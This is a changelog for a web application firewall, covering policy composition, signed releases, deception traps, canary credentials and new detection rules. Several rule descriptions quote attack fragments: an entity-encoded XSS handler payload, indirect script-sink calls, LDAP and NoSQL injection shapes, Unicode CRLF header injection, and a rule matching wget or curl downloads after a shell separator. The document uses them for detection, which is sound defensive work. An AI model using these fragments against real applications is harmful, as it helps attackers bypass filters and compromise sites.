This records shipped behavior rather than proposed features. Container builds use `latest` plus unique build tags/digests; these dated entries are not semantic-version releases. Starting with `v0.1.0-rc1`, tags cut signed semantic-version releases through the release workflow (cosign-keyless image and rule-feed artifacts; see [release engineering](docs/image-builds.md)).

## v0.1.0-rc1 — first signed release candidate

First tagged release candidate. Everything below shipped on `main` behind CI-gated, independently reviewed pull requests; the pre-rc1 hardening fixes are folded in.

Protection and detection:

- **Policy stacking (schema 32).** Policies assigned to the same client scope (identical CIDR sets, or the default) now compose by union-at-compile into one engine binding — a second default assignment joins the scope instead of displacing it. Modes compose most-protective; allow lists, methods and set-membership intersect; block lists, exclusions and budgets union/most-restrictive; rules dedupe by ID. Per-request cost stays a single evaluation pass regardless of contributor count. [Composition semantics](docs/policies.md).
- **Endpoint rate limits.** Per-endpoint pattern limits (≤32 per policy) ride the shared rate-state backend beneath site aggregates; first-match precedence; `snapshotCacheFormat` 4. Denials carry `endpoint_rate`. [Endpoint limits](docs/shared-rate-state.md).
- **Client TLS fingerprinting, phase 1 (schema 33).** Opt-in per application: a JA4 fingerprint computed from the ClientHello keys one additional shared flood budget and surfaces as a site-scoped keyed HMAC on access rows, exports and evidence — never a raw JA4, never cross-site comparable, never client-supplied. Redis-outage fail-closed semantics unchanged. [Client fingerprinting](docs/headers-and-cidrs.md).
- **Visitor block page with correlation.** Accessible HTML block pages on WAF denials (per-site title/contact/reference), an `X-Request-ID` stamped on every public response including application-auth flows, and an access row whose `request_id` always matches the header a visitor quotes.
- **Feed growth caps.** `RULE_FEED_SOURCE_LIMIT` (default 2,000) bounds rules per source and `COMMUNITY_RULE_BUDGET` (default 2,000) bounds the workspace total; enforcement is transactional with last-good retention, growth-bounds-not-incumbent-bounds, and every surface (chips, policy-capacity, feed-stale alerts) shows the counts.
- **Cost-of-protection panel.** Per-application WAF-added latency and engine counts, measured and visible.

Operations and platform:

- **Investigation history.** Full filter set on access and audit logs (time, site, IP/CIDR, decision, status, rule, request ID, host, policy, path class) with strict 400s on unknown parameters, stable `(at,id)` cursor pagination, and a bounded 10,000-row CSV/JSON export that rejects over-cap windows and neutralizes spreadsheet-formula cells.
- **Configuration export/import with a tested restore drill.** Versioned secret-free bundles (sites, policies, assignments, rules, address inventory, alert rules, non-secret settings), single-transaction import reusing the dashboard APIs' own validation, dry-run diffs, and a drill proving a restored deployment proxies and blocks identically.
- **Signed releases.** Tag-triggered workflow: full gate stack, image published with `vX.Y.Z` + digest tags, cosign keyless signing of the image, the community rule package and the release descriptor, in-workflow verification, and a stdlib feed-client verifier that fails closed on unsigned official feeds and surfaces custom sources as untrusted.
- **Administrator hardening (schema 31).** `owner`/`operator`/`read_only` roles enforced before every management route; TOTP MFA with sealed secrets, recovery codes and replay refusal; password reset via audited host-side token; session inventory with cross-replica revocation.
- **Managed engine budget.** `MANAGED_ENGINE_LIMIT` (default 8) caps compiled engine sets with the cost visible on the policy-capacity surface.

Pre-rc1 hardening:

- Strip NUL from path classes before the access-log batch (#75) and from captured evidence facts before the traffic-evidence jsonb batch (#81) — closing the audit-suppression class where one poisoned value rolled back the whole stored batch; burn the MFA confirmation code, advisory-lock role changes and enforce ticket single-use (#70); intersect composed country allow lists so stacking only ever tightens (#74); committed regression test for the key-id side of the keyless-cert import check (#71).

## v1.0.0 — 2026-12-28

### Added

#### Published image covers 64-bit ARM as well as Linux/amd64 (#707)

- **One image tag for two platforms.** The published tag is now a single `linux/amd64` and `linux/arm64` OCI image index, so the same compose file and installation commands work on 64-bit ARM hosts. The dashboard and Go stages build on the native builder and the ARM binary is cross-compiled; only the small final stage runs under emulation, keeping the amd64 path native.
- **ARM build and checks run in their own job, in parallel with the amd64 build and checks.** The ARM image is cross-compiled on the native builder and checked on an ARM runner: the merge queue builds `linux/arm64` natively and runs the ARM checks before a change enters main; on main and release builds the `linux/arm64` variant is pulled onto an ARM runner and started with PostgreSQL, checking healthy status, sign-in, a proxied request and a blocked attack, then running the attack regression suite on ARM. Publishing waits for both the amd64 and ARM checks and a failure stops publishing; ARM builds and checks never run on pull requests, and the existing amd64 merge-queue check is unchanged.
- **Release metadata covers the whole index.** Signing, cosign verification, release evidence (which now records the platforms) and the source revision label apply to the multi-platform index digest.
- **Experimental support documented.** The README and deployment guide state that the image runs on 64-bit ARM (Raspberry Pi 4 and 5, Apple silicon Macs through Docker) as experimental until #708 has measured it on a Raspberry Pi.

#### One live traffic summary for the Live page, the API and MCP (#556)

- **Shared live traffic summary.** `GET /api/live-traffic/summary` and the MCP tool `get_attack_summary` return the same body from one server-side code path: `status` (state, stable reason code, plain sentence and advice with the operation that carries it out), `incidents` (block kind, level, count per minute, applications, main sources, main address, first and last seen, whether anything from the same addresses got through), `totals` (requests, allowed, blocked, observed; internet and LAN), `applications` (status, counts, 30-minute trend, idle applications and "No matching application"), `sources` (countries with map point, LAN, unknown, gateway), `timeline` (half-minute steps), `top` (kinds, stopped addresses, rules, countries), `groups` (blocked rule sets with the many-clients false-positive split and the not-blocked requests from blocked addresses) and `coverage` (answer time, window covered, lost events, retention and truncation).
- **One filter everywhere.** The summary takes `minutes` (1, 5, 15, 30 or 60; default 5), `site_id`, `country`, `source`, `exclude_local`, `client_ip`, `kind`, `rule_id`, `result` (`allowed`, `blocked`, `observed`) and `q`, and the same filters now work on the bounded `GET /api/live-traffic` event tail and in `GET /access-logs` (with `rule_id` matching managed signature rule ids as well as custom rules). `observed` covers requests let through although a policy in Observe would have blocked them: the network access decision, observing managed signature sets and custom rules, and the recorded method and bot observe signals.
- **Caps and budget.** Lists are capped and carry omitted counts; a default answer stays within 8 KB, and `parts` expands one part by name. One computation is shared per second, filter and caller scope, and a caller limited to some applications sees only those in every part.
- **Upgrade note.** The live traffic reads now require the MCP `evidence` permission: `get_attack_summary` and the MCP routes `GET /api/live-traffic`, `GET /api/live-traffic/summary` and `GET /api/live-traffic/applications/{id}` return request records and client addresses. A `read` key keeps workspace aggregates without request records, which matches the agent access documentation; keys that need live traffic need Evidence. Dashboard sessions are unchanged.

#### The detection pack scores response-header injection attempted through a Unicode line-break substitute (#441)


- **New pack rule 600100 (class `header-injection`).** The classic CRLF rules score a literal CR or LF before a response-header name in the path, query or a form value; the same injection attempted through a character some servers and clients normalize into a line break was not scored — the CJK characters U+560D and U+560A (the one GoTestWAF crlf bypass on main) and the Unicode line separators U+2028 and U+2029. The rule matches such a sequence followed by a response-header name and colon — `Set-Cookie`, `Location`, `Refresh`, `Content-Type`, `Content-Disposition` or `X-Frame-Options` — in path segments, query values and form values, percent-encoded or raw. CJK prose containing those characters, percent-encoded UTF-8 paths, an ordinary colon after CJK text and header names in prose without the line-break character do not match.
- **Held-out set `header-injection-unicode`** (11 attacks, 9 benign look-alikes) recorded on main before the fix; the pack walk covers it and the rule blocks every attack case.

#### The detection pack catches download commands and tag-split event handlers in values no parser decodes (#440)


- **New pack rules 600110 (class `shell-commands`) and 600120 (class `modern-xss`), each in its own file.** 600110 scores a download tool (`wget`, `curl`, `fetch`, `aria2c`, `lwp-download`, `tftp`) right after a shell separator or substitution, fetching a URL. 600120 scores an `on…` event-handler attribute whose name is split by an inserted tag, followed by a call. CRS already scores the plain forms in query and form values; the pack rules also see them when the value reaches the engine percent-encoded in a placement no parser decodes, such as a multipart form part. Prose naming the tools, documentation with a separator after the command, and markup with a closing tag after "on" do not match.
- **Upgrade note.** Policies with `managed_signatures.detection_pack` on, the baseline default, get these rules with the next community feed release. A multipart field that carries shell sessions or raw HTML snippets of this kind can now score. Exclude rule 600110 or 600120, scoped to that field, or turn `detection_pack` off to restore the previous behaviour.

#### URL hosts written in Unicode enclosed alphanumerics (#422)


- **Homoglyph URL hosts.** A host name written in circled Latin letters or fullwidth alphanumerics normalizes to an ordinary ASCII host under IDNA mapping, so a URL fetch with such a host works at the resolver while host-based and SSRF patterns see no recognizable host. Detection pack rule 600130 (`homoglyph-hosts.conf`) scores a homoglyph in a URL's authority (after a scheme or `www.`, before the first path separator — homoglyphs in an ASCII host's path or query do not count) or a bare dotted host of homoglyph letter labels, in query, form, JSON and XML values. Circled digits (list markers), parenthesized letters and mathematical alphanumeric symbols are not IDNA-mapped and do not match.

#### event handlers with entity-encoded call parentheses (#421)


- **A pack rule scores event handlers calling script sinks through entity-encoded parentheses.** A payload such as `&gt; src onerror=confirm&amp;lpar;1&amp;rpar;&lt;` carries no literal tag and no literal parenthesis — the angle brackets and the call are HTML character references, encoded once or more — so the tag-matching XSS filters and the paren-matching sinks do not see it; in a URL query the raw ampersands shred the payload across parameters, which is how both remaining GoTestWAF community-xss bypasses passed. Rule 600043 (class modern-xss, paranoia level 1, scoring only) matches an `on<name>=` handler followed by one of the known script sinks and the encoded opening parenthesis — named (`&lpar;`), decimal (`&#40;`) or hexadecimal (`&#x28;`), with any number of `&amp;` layers — across the raw undecoded request URI and the parsed arguments, names and body. Ordinary markup and prose (entity-encoded tags with no handler, parenthetical prose, an on-prefixed word before an equals sign, a handler calling an application function, a sink word in prose without a handler) do not match.

#### Rerunnable agent defence drills for real-time CVE and live-attack scenarios (#413)

- **Five MCP-only drill scenarios.** `tests/agent-defence-drills.py` boots an isolated stack per scenario and drives it as a scripted reference agent using only the documented MCP tools and bundled agent skill: a new CVE with no rule, a new CVE with a community rule, a live scanner and exploitation campaign, a false-positive storm after an agent change, and an unattended attack. Each run records every tool call with its wall time and result bytes, frictions, guesses and failures, and writes JSON plus a summary table.
- **Measured results and gaps.** `docs/agent-defence-drills.md` records one measured run against `8ec035f` (e.g. `cve-no-rule`: 25 calls, 530,777 bytes, 8.05 s to block; `live-attack`: 16 calls, 164,126 bytes, 10.07 s to notice, 12.37 s to mitigate) and the ranked gaps filed as #551–#559: missing per-application technology labels, an unfiltered 216 KB catalogue with no feed freshness or new-rule notice, the full 100-rule baseline blocking native virtual patches, no temporary per-application block, an observe-to-block two-receipt simulation, no grouped attack/FP view, scattered change attribution, no default alert/wake path, and six-hour traffic retention for an overnight window.
- **Self-test.** `tests/agent_defence_drills_test.py` (with a Go wrapper) covers the grouping, ledger, subnet and summary helpers without Docker.

#### High-availability reference deployment and rehearsed failure runbook (#412)


- **A supported multi-replica topology.** `compose.ha.yaml` and `deploy/haproxy.cfg` run two Aegis replicas behind a TCP pass-through load balancer with HTTP `/readyz` health checks, PROXY protocol v2, the optional Redis counters and one PostgreSQL instance. `docs/high-availability.md` describes the load-balancer requirements, a PostgreSQL recovery approach (managed failover or streaming-standby promotion) and the runbook for each failure.
- **Rehearsed measurements.** `tests/ha-rehearsal.py` runs the failure scenarios against an isolated Compose project — killing one replica, interrupting PostgreSQL, restarting a replica while the database is down, restoring PostgreSQL and stopping Redis with shared enforcement on — and records traffic impact, readiness, configuration staleness, logging loss and recovery time. The recorded run passed 32 checks with no traffic failures in any scenario; a database outage loses dashboard access-log history for requests served during it (all still reach stdout), and a replica restarted while the database is down stays unready while its public listener accepts TCP connections and fails the TLS handshake (probed with a PROXY protocol v2 header, as the balancer sends; a ready replica completes the same handshake), so the balancer must health-check `/readyz`.

#### Production deployment path that pins and verifies the image digest (#411)


- **`compose.production.yaml` deploys only a digest-pinned image.** The app service has no image default and no `pull_policy: always`: `AEGIS_IMAGE` must name an explicit `image@sha256:<digest>` reference, so a recreate or upgrade only ever happens when the operator changes the digest. `scripts/deploy-production.sh` is the setup command — it refuses to start without a digest-pinned `AEGIS_IMAGE` and otherwise runs `docker compose -f compose.production.yaml up -d` (extra arguments, e.g. `--force-recreate` on an upgrade, are forwarded). The `latest` quickstart stays and follows main; version tags start with `v1.0.0`.
- **The deployment guide documents the whole procedure:** finding the release digest, verifying its cosign keyless signature before deploying (the check fails on a tampered or unsigned digest), recording the currently running digest before an upgrade, upgrading to a new verified digest, rolling back to the recorded one, and the schema-compatibility rules that govern rollback.
- **`tests/production-deploy.py` verifies the properties end to end** against a disposable local registry and Compose project: the deploy script and the Compose file refuse to start without a digest-pinned `AEGIS_IMAGE`, a digest-pinned deploy recreates with the same image digest until the operator changes it, and the running container reports the pinned reference. `make production-test` runs it; the PR image workflow runs it on every build.

#### Adversarial resource-exhaustion harness and resource-limit reference (#400)

- **New harness.** `tests/resource-exhaustion.py` runs connection-, parser-, detection- and state-level attacks against an isolated Compose stack (its own network and loopback ports, documentation hostnames and IP ranges only). For each attack it records the limit that stopped it (or none), peak memory, CPU, goroutines and file descriptors, concurrent legitimate-client latency, and whether the request failed closed or reached the upstream. `--short` runs in about three minutes for CI; the default long mode observes the read and idle timeouts and the 100,000-entry state caps. `make resource-test` runs the short mode.
- **Limits documented.** The new [resource limits](docs/resource-limits.md) page lists every per-request, per-client and per-replica bound, its default and how to change it, from listener timeouts and inspection ceilings through rule-engine and state-table caps to management and logging bounds.

#### The detection pack's call, apply and bind sink rules inspect XML and SOAP bodies (#390)


- **Pack rules 600090–600092 (class `modern-xss`) now also read XML element text and attribute values.** A body under `text/xml`, `application/xml`, `application/soap+xml` or a `+xml` type is parsed by the XML body processor, so its text reached neither `ARGS` nor `REQUEST_BODY`, and a sink such as `alert.call(null,1)` inside a SOAP element was not scored. The rules now add the `XML:/*` (element text, CDATA included) and `XML://@*` (attribute values) targets; the patterns are unchanged.
- **Upgrade note.** Policies with `managed_signatures.detection_pack` on, the baseline default, get this change with the next community feed release. An XML API that carries JavaScript calling these functions through `call`, `apply` or `bind` in element text or attributes can now score; exclude rules 600090–600092 for that path if so.

#### The detection pack catches SMTP session verbs injected after a line break (#389)


- **New pack rule 600022 (class `mail-command`).** After a CR LF or LF, it scores `QUIT` or `NOOP` alone on the line, and `HELO`, `EHLO` or LMTP `LHLO` followed by a dotted host name or an address literal (`[192.0.2.1]`, `[IPv6:…]`). Verbs are upper case, as for rule 600020. A line that continues into prose ("QUIT SMOKING NOW", "HELO is the SMTP greeting") and words such as "QUITO" do not match.
- **Upgrade note.** Policies with `managed_signatures.detection_pack` on, the baseline default, get this rule with the next community feed release. A field where users paste raw SMTP transcripts can now score. Exclude rule 600022, scoped to that field, or turn `detection_pack` off to restore the previous behaviour.

#### Field-declaration learning, stage 1: observe (#326)

- **Learned field shapes.** A per-application `field_learning` policy option (off by default; `observe` records) summarizes, for allowed requests only, every observed field per endpoint (method + normalized path class): the sample count, the distinct-client count (a keyed hash, never an address), the length range and per-shape counts (numeric, identifier, prose, markup, search, mixed). Shapes and counts only — never a request value — bounded per application (256 endpoints), per endpoint (64 fields) and per field (128 client hashes), expiring after 24 hours without traffic. `GET /api/field-learning?site_id=` reads the summaries. Blocked, bot-flagged or rule-flagged (managed signature or custom rule) requests are excluded (a poisoned stream cannot teach a shape), the capture runs inside the managed-signature inspection so learning requires managed signatures to be enabled, the capture is bounded at 32 fields per request, and the fold happens in the deferred access closure off the response path. Drafts, the accept/edit/reject review surface and drift reporting are stages 2–4.

#### Detect LDAP extensible-match and nested-negation filter injection (#285)


- The detection pack's LDAP filter rules gain three scoring rules: an extensible-match assertion (`attribute[:dn]:<dotted OID or rule name>:=value` — the shape `userPassword:2.5.13.18:=x`), an injected filter fragment (a wildcard or branch operator directly followed by a parenthesis, together with a nested negation `(!(` or an `objectclass=*` filter, in either order), and the same fragment shapes in their percent-encoded form — which is what multipart and JSON parts carry when a client URL-encodes a filter and no layer decodes it there. Times, host:port pairs, bare OIDs in documentation, Pascal's `x:=`, arithmetic like `3*(2+1)` and character-by-character percent-encoding documentation do not match. The signed feed is rebuilt.

#### The detection pack catches NoSQL server-side JavaScript injection (#278)


- **New pack rules 600070–600072 (class `nosql-server-js`).** They score a value that carries server-evaluated JavaScript into a NoSQL context. 600070 covers a statement separator, a timer variable and a loop (a busy-wait stall). 600071 covers `this.<field>` used as a predicate at the start of a value or after a quote, `||`, `&&` or `;return` breakout. 600072 covers database and map-reduce helpers applied to the document or a collection (`db.<coll>.find(`, `db.getCollectionNames(`, `emit(this`, `tojson(this`, `Object.keys(this)`).
- **Upgrade note.** Policies with `managed_signatures.detection_pack` on, the baseline default, get these rules with the next community feed release. A field that legitimately carries MongoDB shell code now scores. Exclude the rule IDs, scoped to that field, or turn `detection_pack` off to restore the previous behaviour.

#### The detection pack catches script sinks invoked through call, apply and bind (#277)


- **New pack rules 600090–600092 (class `modern-xss`).** A script sink (`alert`, `confirm`, `prompt`, `print`, `eval`, `setTimeout`, `setInterval`, `execScript`, `Function`) invoked indirectly now scores. 600090 covers the sink, optionally in parentheses or a comma expression, followed by `.call(`, `.apply(` or `.bind(`. 600091 covers `Reflect.apply(` naming a sink. 600092 covers `call.call(` or `apply.call(` naming a sink. Whitespace and short `/* */` comments around the dot are allowed. The receiver must be the sink, so `fn.call(this)` and `(handler).apply(ctx, args)` do not match.
- **Upgrade note.** Policies with `managed_signatures.detection_pack` on, the baseline default, get these rules with the next community feed release. A field that carries JavaScript invoking these functions now scores. Exclude the rule IDs, scoped to that field, or turn `detection_pack` off to restore the previous behaviour.

#### Optional access-log spool with loss accounting by cause (#274)


- **Durable delivery before the database write.** Setting `ACCESS_SPOOL_DIR` (absolute path on a local disk) appends every flushed access-log batch to an fsynced segment file before PostgreSQL is attempted. A database outage backs up into the spool with delivery retried at most once per second; a graceful shutdown or process kill leaves undelivered batches spooled for replay after restart. The append cost (one write plus one fsync per batch of up to 1,000 events) lands on the database writer worker, never the forwarding goroutine.
- **Idempotent replay.** Each access row carries a per-request id assigned at enqueue; records replayed after a restart skip ids already stored, so a crash between the database commit and the segment deletion stores no duplicate rows. A segment is deleted only after every record in it is stored.
- **Bounded and counted, never silent.** The spool is capped by `ACCESS_SPOOL_MAX_BYTES` (default 64 MiB, 1 MiB–1 GiB) and `ACCESS_SPOOL_MAX_AGE` (default 24 h, 1 m–168 h). A record tail torn by power loss is detected by its length prefix and CRC at the next start, truncated, and its declared event count is reported.
- **Loss accounting by cause.** `aegis_access_logs_dropped_by_cause{cause="spool_overflow"|"spool_expired"|"spool_corrupt"|"spool_write_failed"}`, `aegis_access_spool_bytes` and `aegis_access_spool_pending_events` gauges, and `/api/status` fields (`access_spool`, per-cause drop counts) make every lost request attributable. The spool losses also feed the per-replica sequence reconciliation: a batch the spool refused or failed to write counts as a database-unavailable loss, and events dropped while the spool was replayed (a torn tail, a record past the age cap) count as crash-recovery losses — `aegis_access_logs_dropped_by_cause{cause="crash_recovery"}` lights up exactly when the replay work loses something. Without the spool, behavior is unchanged.

#### access-evidence sequence and loss accounting, stage 1 (#273)


- **Every access event carries a replica id and a per-replica sequence number (schema 38).** All three emission sites stamp both at emission, before the writer queue is checked, so an event dropped by a full queue still consumes its sequence — a gap in the persisted `access_logs` sequence is detectable by any reader. Stored rows, the CSV/JSON export, the stdout security-telemetry stream and evidence re-exports all carry `replica` and `sequence`, with a composite index on `(replica, sequence)`.
- **Drops are counted by cause.** The single dropped counter becomes `queue_full`, `database_unavailable` and a `crash_recovery` bucket that stays zero until the stage-2 replay work lands. The invariant each replica satisfies is `generated = persisted + dropped`.
- **The counters are surfaced everywhere.** `GET /api/status` reports `dropped_access_logs`, `dropped_access_logs_by_cause` and `access_events_generated`; the dashboard overview aggregates the same per-replica numbers from heartbeat rows; Prometheus exposes `aegis_access_logs_dropped_by_cause{cause}` and `aegis_access_events_generated` alongside the existing total. A new `access_log_loss` alert kind (global-only, like `management_plaintext_non_loopback`) fires on any events a replica lost in the window, with per-replica counts and causes in the details, evaluated from heartbeat deltas.
- **No new loss can hide.** Queue-full drops at the three emission sites, batch insert failures and writer-drain failures all increment their cause counter; the sequence numbers the dropped events consumed make the loss visible in the row data too, not only in the counters.
- **Upgrade note.** Existing rows backfill with `replica ''` and `sequence 0`; gaps in historical rows are not asserted. Delivery, fault-injection and crash-replay instrumentation are stage 2 (tracked separately).

#### deception response actions (#246)


- **Rules can answer with deception instead of a plain block.** Policy rule actions now include `divert`, `tarpit` and `decoy`, armed by the policy's optional `spec.deception_actions` settings block (`divert_upstream`, `divert_seconds`, `tarpit_seconds`, `tarpit_max_concurrent`, `tarpit_max_per_client`, `decoy_bytes`); saving a policy whose rules use one of these actions without its matching knob is rejected. Deception executes only under a block-mode policy, after the hard deny stages, and replaces the 403 a matching rule would otherwise return.
- **`divert` sends the client to an alternate upstream.** The matched client is proxied to the configured upstream through the gateway's forwarding machinery for the whole window (1–86400 s), sticky per client, site and policy; while the window is active their requests never reach the real application, and an unreachable divert upstream fails with 502 rather than falling back. The sticky table is capped (8192 clients) and expires.
- **`tarpit` holds the connection with a slow 200.** The response drips 16 bytes every 500 ms until the configured duration (1–300 s); concurrent tarpits are capped per replica (default 64) and per client (default 4), and past a cap the request degrades to an immediate plain block instead of holding another connection.
- **`decoy` serves a bounded fake page.** The generated HTTP 200 stays within the configured byte budget (1–65536) and echoes the probed path truncated and HTML-escaped.
- **Audited and bounded everywhere.** Access logs carry the `deception_divert`, `deception_divert_active`, `deception_tarpit`, `deception_tarpit_capped` and `deception_decoy` signals, and the response source is labelled `divert`, `tarpit` or `decoy`. A deception rule whose policy later lost its settings degrades to a plain block at compile, composed stacks take the first member's whole deception block, and the simulation gate answers a matched deception rule with the `block` verdict. The sealed snapshot cache format moves to 6, carrying the per-policy deception action settings.

#### Canary credentials that alert when a harvested decoy is used (#245)

- **Minted decoy secrets per policy (schema 43).** A policy can carry canary credentials — `api_key`, `bearer` or `basic` shapes — minted through `POST /api/policies/{id}/canary-credentials` and planted in decoy content (a trap-path response, a decoy config file, an HTML comment) named by the free-text `placement`. Only the SHA-256 of the canonical value is stored; the plaintext appears exactly once, in the mint response. Rotation is mint-and-revoke: `DELETE /api/policies/{id}/canary-credentials/{cid}` marks the row revoked so it stops matching, leaves the listing and frees its cap slot, while the row stays so trip alerts keep naming its placement; a stored value is never rewritten in place. A policy holds at most 20 active canaries; `expires_at` retires a canary without deleting it. Listing (`GET`) never returns the value or its hash. All three routes are in the MCP catalog (`read` for the list, `enforce` for mint and revoke).
- **Every request is watched, bounded and invisible.** The selected policy binding carries a compiled hash set (round-tripped by the snapshot cache, so the offline boot fast path matches exactly like a fresh load), and each request's candidates — the Authorization credential (bearer token, decoded basic pair, raw value), cookie values, header values and bounded form/JSON body string fields (256 KiB prefix, 512 fields, depth 8, values ≤512 bytes, ≤256 candidates) — are hashed once and looked up. A trip changes nothing the client sees: the request is answered and forwarded ordinarily, and the access row gains one `canary_trip:<id>` signal per tripped credential (a value repeated across locations in one request trips once). Policies with no canaries skip the stage entirely.
- **A trip is the strongest client-risk signal.** `canary_trips` joins the contribution set with a default weight of 100 (0 disables, 0–100 bounds) — a harvested value exists nowhere but planted decoy content, so it outweighs every heuristic. The `canary_trip` alert-rule kind counts trips in its window and its details name the harvested placement(s) while the credential's row still exists. The lookup is benchmarked (`BenchmarkCanaryLookup`: 20-canary binding, 33-candidate request).
- **Dashboard surfaces.** The signals panel labels canary trips, and the alert-rule kind list includes them.

#### deception trap paths, stage 1 (#244)


- **Policies gain a `deception` option: bounded trap paths answered by the gateway itself.** A policy may declare up to 32 trap rules — a path pattern (prefix or exact, the same scoped-exclusion path semantics as endpoint rate overrides, at most 1024 bytes) and an optional canonical-uppercase HTTP method. A matching request is answered with a decoy — a standard 404 (default), an empty 200, or a static HTML page of 1–4096 bytes served as `text/html` with `Cache-Control: no-store` — and never forwarded upstream, so the application never sees the probe. The option is off unless the spec carries traps, applies per client scope like the rest of the policy, stacked scopes concatenate their trap lists (past 32 rejected at save), and bypass-listed clients never match traps. Unknown keys at both nesting levels are rejected by name; an explicitly empty trap list is the off state.
- **Every trap hit records the `trap_path` client-risk signal (default weight 8).** The signal feeds the existing risk scoring — evidence key `trap_paths` — making it the sixth signal class alongside rule hits, scanner paths, upstream 4xx, challenge failures and rate denials; the Redis/Dragonfly risk operation, its Lua script and the shared counters' wire format widen from five to six counts per slot in lockstep.
- **The policy editor gains a structured Deception traps editor** under Shared protection, with an opt-in **Load suggested starter list** — 11 common probe paths (`/.env`, `/.git/`, `/wp-login.php`, …) shipped in `web/src/suggested-traps.json`. A repository test asserts every suggested entry is a valid trap and that no legitimate-corpus path the efficacy suite replays matches any of them, so neither file can drift into a false positive.
- **Stage 1 of the deception epic (#243).** Robots.txt `Disallow` merging (`robots_ignored`) and HTML/form honeypot injection (`honeypot_field`) are tracked as follow-up issues in the same milestone.

#### protocol coverage investigation (#241)


- **WebSocket frames, binary gRPC and HTTP/3 are priced.** A design document (docs/protocol-coverage.md) covers, per protocol, the attacks carried, what inspection needs in this architecture, measured or estimated costs, failure modes and a recommendation with its follow-up scope: a bounded, sampled inbound WebSocket frame inspector (the prototype measures frame parsing at ~0.3 µs and a full engine transaction at ~1.1–1.8 ms per message, so unsampled per-frame inspection is priced out); a schema-less gRPC string-extraction tier now with the descriptor tier linked to the API-contract import path and reflection rejected; and HTTP/3 terminated at the gateway on the same handler with opt-in Alt-Svc, refused 0-RTT and the UDP DoS engineering as the real work. Prototype benchmarks (internal/app/protocol_coverage_benchmark_test.go) run against the real managed-inspection engine; docs/limitations.md links the investigation.

#### Verified crawler identities (bot intelligence, stage 1) (#240)


- **Verified crawlers.** A policy's `bot_challenge.verified_crawler_mode` (off, the default / signal / allow) governs a new verified-crawler signal: a client claiming a known crawler's user agent (Googlebot, Bingbot, PetalBot) is verified against the vendor's published IP ranges and, within a rate-limited, time-boxed budget, forward-confirmed reverse DNS. In `allow` mode a verified crawler skips the bot challenge (the flood budget still shapes traffic, and the access log carries the verifying method); a claim that fails verification adds a +70 `spoofed_crawler` risk contribution.
- **Bounds and privacy.** Published ranges answer without DNS; reverse lookups are cached for 6 hours in a bounded IP-keyed cache (the documented retention — nothing else is stored), rate-limited to four per second per replica and time-boxed at 3 seconds; a failed or timed-out lookup is never verified. No cross-application profiling, nothing exported, and the mode is the operator control that turns the signal off.
- Session behaviour, endpoint sequences and Aegis-observed reputation follow in the filed stages.

#### Online encryption-key rotation (#239)


Sealed material — certificate private keys, ACME account keys, DNS-provider tokens, notification-channel and identity-provider secrets, bot-challenge answers, the shared rate-state password, AI-provider keys and administrator TOTP secrets — can now move to a new encryption key without downtime. `ENCRYPTION_KEY_PREVIOUS` configures a read-only ring of previous keys: the primary key stays the only sealing key, reads resolve each row's stored key identifier through the ring, and a background worker re-seals old rows onto the primary key in bounded per-row transactions with progress on `GET /api/key-rotation`. Rotation is reversible until the old key is removed, and removal is refused while any row still uses it: initialization fails naming the tables and counts, and the status route reports the stranded identifiers. Restarts and mid-rotation database restores resume from whatever is stored. [Rotation runbook](docs/deployment.md#encryption-key-rotation).

#### API contract import and endpoint inventory (#237)


- **Applications declare their API surface.** `POST /api/sites/{id}/api-contract` imports an OpenAPI 3.0/3.1 document (JSON object or YAML text) per application; each import is versioned and audited (`api_contract.imported`), and the derived endpoint inventory replaces the previous one wholesale. `GET /api/sites/{id}/api-contract` summarizes the current import; `GET /api/sites/{id}/api-contract/endpoints` lists its inventory — method, path template, parameters (name, location, required) and request content types — ordered by path then method.
- **The parse is strict and bounded (schema 39).** No external reference fetching, no code execution, no speculative parsing; OpenAPI/Swagger-2.0 documents and malformed input are rejected with a clear 400 before anything is stored. Hard caps bound paths (2,000), endpoints (16,000), parameters per operation (64), content types (32), reference depth and total resolutions; NUL bytes are refused because jsonb cannot store them. YAML anchors and aliases are refused before the document is decoded — storing their shared values would expand a ~900-byte document to gigabytes, so reuse belongs to `$ref` — and the stored document is capped at 16 MiB as a backstop. Path-template parameters the document forgot to declare are inventoried as required path parameters; declared parameters win.
- **Scoped administrators keep their boundary.** The routes reuse the per-application administrator scoping from #142: an out-of-scope application is denied before any handler runs, and the routes are classified in the agent operation catalog (`read` for the reads, `configuration` for the import).

#### API contract validation logs request violations in Observe (#237)


- **Imported API contracts now validate requests in Observe.** An application with an imported OpenAPI 3.0/3.1 document (schema 44) validates path/query/header/cookie parameters, request content type, and JSON or form request body schemas. Each mismatch is logged on the access row in `api_contract_violations` with endpoint, field and rule, plus the `api_contract_violation` signal; responses are never changed. Unsupported schema keywords, external references and validation limits fail closed as an `api_contract_anomaly`. Undeclared method+path requests are recorded as `undeclared_endpoint`. Validation is bounded by body, query, JSON depth/value, schema depth/reference, step and violation counts (see [docs/api-contract.md](docs/api-contract.md)).
- **Snapshot and storage wiring.** Imports bump `config_version` so replicas refresh the compiled validator, and the sealed snapshot cache format carries contracts (format 10). Observed-traffic inventory columns remain a separate follow-up stage on #237.

#### Declared field content types for shell, SQL, code and markdown (#230)


- **Operators can declare what a request field holds, and each type sets aside only its own rule families.** Application field declarations now accept `shell` (CRS 930 and 932), `sql` (CRS 942), `code` (930 and 932; no blanket 941 XSS waiver) and `markdown` (CRS 930 and 932 plus 941100 and 941160 for fenced code and inline HTML), beside the existing `rich-text` type, which is unchanged (#230). The mapping is fixed in code, documented and tested; an unknown content type or location waives nothing. A declaration covers its own location only: a match is set aside only when every location carrying the field name is declared for the matched rule, and a name that also occurs in an undeclared location keeps its weight.
- **Waived matches still produce evidence.** `managed_signatures.field_declaration_waivers` names each declaration (`path_prefix`, `location`, `field_name`, `content_type`) and the `waived_rule_ids` it claimed; the waived hits stay in `rule_ids`, and non-rich-text declarations add the `field_declaration_waived` signal. `rich-text` declarations keep `rich_text_waived_rule_ids` and `rich_text_waived`. The policy keeps its `declarations` switch and `declaration_content_types` allowlist (now exposing all five types in the policy editor).
- **Upgrade note.** No declaration, no change: the default settings keep every request scored as before. Declarations are off by default per policy only through `declarations: off`; an existing rich-text declaration behaves exactly as it did.

#### Policy edits can be canaried before they govern responses (#225)


- **The canary lifecycle.** `POST /api/policies/{id}/canary` stores a policy edit as the pending next revision with an observe window (15 minutes by default, at most 24 hours) instead of applying it: the active spec is untouched, so no response changes during the window. The gateway evaluates the pending revision's managed-signature decision on the same requests and records where it differs from the active one as `would_change` samples — the directional split (would block more / would allow more) and the matched rule IDs, never request bodies, capped at 200 stored samples per canary.
